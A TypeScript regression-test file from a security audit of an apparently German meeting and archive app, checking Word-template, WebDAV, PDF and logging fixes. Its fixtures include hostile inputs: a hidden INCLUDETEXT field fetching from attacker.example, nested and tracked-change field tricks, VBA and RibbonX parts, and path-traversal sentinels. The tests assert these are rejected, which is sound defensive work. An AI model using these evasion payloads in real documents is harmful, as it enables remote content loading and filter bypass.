// SPDX-License-Identifier: AGPL-3.0-only
// Copyright (C) 2026 Leviora Studio
// Regression tests for security audit round 5 (pure logic, no database).
import "dotenv/config";
import { test } from "node:test";
import assert from "node:assert/strict";
import { PDFDocument, StandardFonts } from "pdf-lib";

const R = "http://schemas.openxmlformats.org/officeDocument/2006/relationships";
const MC = "http://schemas.openxmlformats.org/markup-compatibility/2006";

async function wordTemplate({ rels = "", body = "", extra = [] as { name: string; data: string }[] }) {
  const { unzipOffice, zip } = await import("../lib/zip");
  const { wordTemplateFixture } = await import("./word-template-fixture");
  const files = unzipOffice(wordTemplateFixture()).map((file) => {
    let text = file.data.toString("utf8");
    if (file.name === "word/_rels/document.xml.rels") text = text.replace("</Relationships>", rels + "</Relationships>");
    else if (file.name === "word/document.xml") text = text.replace("</w:body>", body + "</w:body>");
    else return file;
    return { ...file, data: Buffer.from(text) };
  });
  return zip([...files, ...extra.map((file) => ({ name: file.name, data: Buffer.from(file.data) }))]);
}
const ACTIVE = /aktive Inhalte|Makros, ActiveX, Add-ins/;
const begin = `<w:r><w:fldChar w:fldCharType="begin"/></w:r>`, separate = `<w:r><w:fldChar w:fldCharType="separate"/></w:r>`, end = `<w:r><w:fldChar w:fldCharType="end"/></w:r>`;
const instr = (text: string) => `<w:r><w:instrText xml:space="preserve">${text}</w:instrText></w:r>`;

test("AUD-002: AlternateContent branches, leading nested fields and tracked field markers cannot hide active fields", async () => {
  const { inspectWordTemplate } = await import("../lib/meetings/word-template");
  // Baseline: a passive field with a trailing literal stays allowed.
  await assert.doesNotReject(async () => inspectWordTemplate(await wordTemplate({ body: `<w:p>${begin}${instr("DATE \\@ \"dd.MM.yyyy\"")}${end}</w:p>` })));
  // Word evaluates only the Fallback when it does not understand the Choice.
  const alternate = `<w:p>${begin}<mc:AlternateContent xmlns:mc="${MC}"><mc:Choice Requires="w99">${instr("DATE ")}</mc:Choice><mc:Fallback>${instr("INCLUDETEXT \"https://attacker.example/x.docx\"")}</mc:Fallback></mc:AlternateContent>${end}</w:p>`;
  await assert.rejects(async () => inspectWordTemplate(await wordTemplate({ body: alternate })), ACTIVE);
  // A nested field before the literal keyword builds the keyword from its result.
  const leading = `<w:p>${begin}<w:fldSimple w:instr="QUOTE &quot;INCLUDEPICTURE&quot;"/>${instr(" DATE")}${end}</w:p>`;
  await assert.rejects(async () => inspectWordTemplate(await wordTemplate({ body: leading })), ACTIVE);
  // An inserted "separate" would end the instruction early in the checker only.
  const tracked = `<w:p>${begin}${instr("HYPERLINK \"https://ok.example/\" ")}<w:ins w:id="1" w:author="x">${separate}</w:ins>${end}</w:p>`;
  await assert.rejects(async () => inspectWordTemplate(await wordTemplate({ body: tracked })), ACTIVE);
});

test("AUD-021: RibbonX, toolbars and Word VBA data are rejected by relationship type and part path", async () => {
  const { inspectWordTemplate } = await import("../lib/meetings/word-template");
  for (const type of ["http://schemas.microsoft.com/office/2007/relationships/ui/extensibility", "http://schemas.microsoft.com/office/2006/relationships/ui/extensibility",
    "http://schemas.microsoft.com/office/2006/relationships/wordVbaData", "http://schemas.microsoft.com/office/2006/relationships/attachedToolbars"]) {
    await assert.rejects(async () => inspectWordTemplate(await wordTemplate({ rels: `<Relationship Id="x9" Type="${type}" Target="customUI/customUI14.xml"/>` })), ACTIVE, type);
  }
  const customUi = `<customUI xmlns="http://schemas.microsoft.com/office/2009/07/customui"><ribbon startFromScratch="true"/></customUI>`;
  await assert.rejects(async () => inspectWordTemplate(await wordTemplate({ extra: [{ name: "customUI/customUI14.xml", data: customUi }] })), ACTIVE);
});

test("AUD-001: WebDAV path sentinels are rejected or stripped and requests stay below the base path", async () => {
  const { invalidNextcloudFolder } = await import("../lib/nextcloud-config");
  const { sanitizeSegment, withinWebdavBase } = await import("../lib/nextcloud");
  assert.equal(invalidNextcloudFolder("Orlina/Archiv"), false);
  assert.equal(invalidNextcloudFolder("Archiv__PATH_SEPARATOR_POSIX__..__PATH_SEPARATOR_POSIX__.."), true);
  assert.equal(invalidNextcloudFolder("a__path_separator_windows__b"), true);
  for (const raw of ["x__PATH_SEPARATOR_POSIX__..", "__PATH_SEPARATOR___PATH_SEPARATOR_POSIX__POSIX__", "a__PATH_SEPARATOR_WINDOWS__b"]) {
    assert.doesNotMatch(sanitizeSegment(raw), /__PATH_SEPARATOR_(?:POSIX|WINDOWS)__/i, raw);
  }
  const origin = "https://cloud.example.org", base = "/remote.php/dav/files/user";
  assert.equal(withinWebdavBase(`${origin}${base}/Archiv/a.pdf`, origin, base), true);
  assert.equal(withinWebdavBase(`${origin}${base}`, origin, base), true);
  assert.equal(withinWebdavBase(`${origin}/remote.php/dav/files/other/a.pdf`, origin, base), false);
  assert.equal(withinWebdavBase(`${origin}${base}/../other/a.pdf`, origin, base), false);
  assert.equal(withinWebdavBase(`${origin}${base}2/a.pdf`, origin, base), false);
  assert.equal(withinWebdavBase(`https://other.example.org${base}/a.pdf`, origin, base), false);
});

test("AUD-005/006: Chromium gets no secrets and a stalled render is abandoned", async () => {
  const { chromiumEnv, withRenderDeadline, PdfRenderTimeout } = await import("../lib/pdf-render/chromium");
  const env = chromiumEnv({ PATH: "/usr/bin", HOME: "/home/nextjs", TZ: "Europe/Berlin", AUTH_SECRET: "s", ENCRYPTION_KEY: "k", DATABASE_URL: "postgres://x", OIDC_CLIENT_SECRET: "o" } as unknown as NodeJS.ProcessEnv);
  assert.deepEqual(env, { PATH: "/usr/bin", HOME: "/home/nextjs", TZ: "Europe/Berlin" });
  let abandoned = false;
  await assert.rejects(withRenderDeadline(new Promise(() => {}), 20, () => { abandoned = true; }), PdfRenderTimeout);
  assert.equal(abandoned, true);
  assert.equal(await withRenderDeadline(Promise.resolve(7), 1_000, () => { throw new Error("not expected"); }), 7);
});

test("AUD-033: incremental revisions keep the cross-reference kind and never reuse object-stream numbers", async () => {
  const { appendPdfRevision, previousXref } = await import("../lib/pdf-incremental");
  const doc = await PDFDocument.create();
  doc.addPage().drawText("Original", { font: await doc.embedFont(StandardFonts.Helvetica) });
  const streamPdf = Buffer.from(await doc.save());
  const tablePdf = Buffer.from(await doc.save({ useObjectStreams: false }));
  assert.equal(previousXref(streamPdf).kind, "stream");
  assert.equal(previousXref(tablePdf).kind, "table");
  const mutate = async (d: PDFDocument) => { d.setTitle("Revision"); d.getPages()[0].drawText("Second"); };

  const original = previousXref(streamPdf);
  const revised = await appendPdfRevision(streamPdf, mutate);
  assert.deepEqual(revised.subarray(0, streamPdf.length), streamPdf);
  const next = previousXref(revised);
  assert.equal(next.kind, "stream");
  const appended = revised.subarray(streamPdf.length).toString("latin1");
  assert.match(appended, new RegExp(`/Type /XRef [^>]*/Prev ${original.offset}\\b`));
  // Object streams and the old xref stream keep their numbers; new objects start above the old /Size.
  const reserved = [...streamPdf.toString("latin1").matchAll(/(\d+) 0 obj\s*<<[^>]*\/Type\s*\/(?:ObjStm|XRef)/g)].map((m) => Number(m[1]));
  assert.ok(reserved.length > 0);
  for (const number of reserved) assert.doesNotMatch(appended, new RegExp(`(^|\\n)${number} 0 obj`));
  const reloaded = await PDFDocument.load(revised, { updateMetadata: false });
  assert.equal(reloaded.getTitle(), "Revision");

  const revisedTable = await appendPdfRevision(tablePdf, mutate);
  assert.equal(previousXref(revisedTable).kind, "table");
  assert.match(revisedTable.subarray(tablePdf.length).toString("latin1"), /\nxref\n[\s\S]*trailer/);
  // A "startxref … %%EOF" text before the real end is not taken as the last cross-reference.
  const decoy = Buffer.concat([tablePdf.subarray(0, tablePdf.length), Buffer.from("% startxref 9 %%EOF\n")]);
  assert.throws(() => previousXref(decoy), /Querverweistabelle/);
});

test("AUD-027: the inventory export only names condition and lendability when those fields are visible", async () => {
  const { inventoryAvailabilityText } = await import("../lib/inventory-field-projection");
  const all = new Set(["condition", "lendable"]), none = new Set<string>();
  assert.equal(inventoryAvailabilityText({ condition: "defect", availability: "available" }, all), "Defekt");
  assert.equal(inventoryAvailabilityText({ condition: "lost", availability: "available" }, none), "nicht verfügbar");
  assert.equal(inventoryAvailabilityText({ condition: "active", availability: "not_lendable" }, none), "nicht verfügbar");
  assert.equal(inventoryAvailabilityText({ condition: "active", availability: "not_lendable" }, all), "nicht entleihbar");
  // Partially lent bulk items are still available.
  assert.equal(inventoryAvailabilityText({ condition: "active", availability: "available" }, none), "verfügbar");
  assert.equal(inventoryAvailabilityText({ condition: "active", availability: "lent" }, none), "entliehen");
});

test("AUD-020/032/022: log summaries, proxy host entries and confidential defaults", async () => {
  const { logSafeError } = await import("../lib/archive");
  const error = Object.assign(new Error("PROPFIND https://cloud.example/Max Mustermann failed"), { status: 507, response: { headers: { "set-cookie": "x" } } });
  assert.equal(logSafeError(error), "Error (HTTP 507)");
  assert.equal(logSafeError(Object.assign(new Error("insert … params: secret"), { cause: { code: "23505" } })), "Error (code 23505)");

  process.env.RESOLUTIONS_BASE_URL = "https://beschluesse.example.org";
  process.env.PUBLIC_BASE_URL = "https://antrag.example.org";
  const { planResolutionHostRedirect } = await import("../lib/resolutions/hosts");
  // The client-supplied first entry is ignored; the proxy-appended last entry decides.
  assert.equal(planResolutionHostRedirect("beschluesse.example.org, antrag.example.org", "/status/abc", ""), null);
  assert.equal(planResolutionHostRedirect("antrag.example.org, beschluesse.example.org", "/status/abc", ""), "https://antrag.example.org/status/abc");

  const { checkConfidentialDefaults, mergeConfidentialDefaults } = await import("../lib/meetings/templates");
  const { newDefaultTopic } = await import("../lib/meetings/presets");
  const secret = { ...newDefaultTopic("Personalien"), section: "non_public" as const, confidential: true };
  assert.throws(() => checkConfidentialDefaults([secret], [], false, false), /Bereichsverwaltung/);
  // Delegated managers never submit confidential entries; stored confidential defaults are preserved server-side.
  assert.throws(() => checkConfidentialDefaults([secret], [secret], false, false), /Bereichsverwaltung/);
  assert.deepEqual(mergeConfidentialDefaults([], [secret], false, false), [secret]);
  assert.doesNotThrow(() => checkConfidentialDefaults([secret], [], true, false));
  const miscellaneous = { ...newDefaultTopic("Sonstiges"), section: "public" as const, confidential: true };
  assert.throws(() => checkConfidentialDefaults([miscellaneous], [], true, true), /Sonstiges/);
});
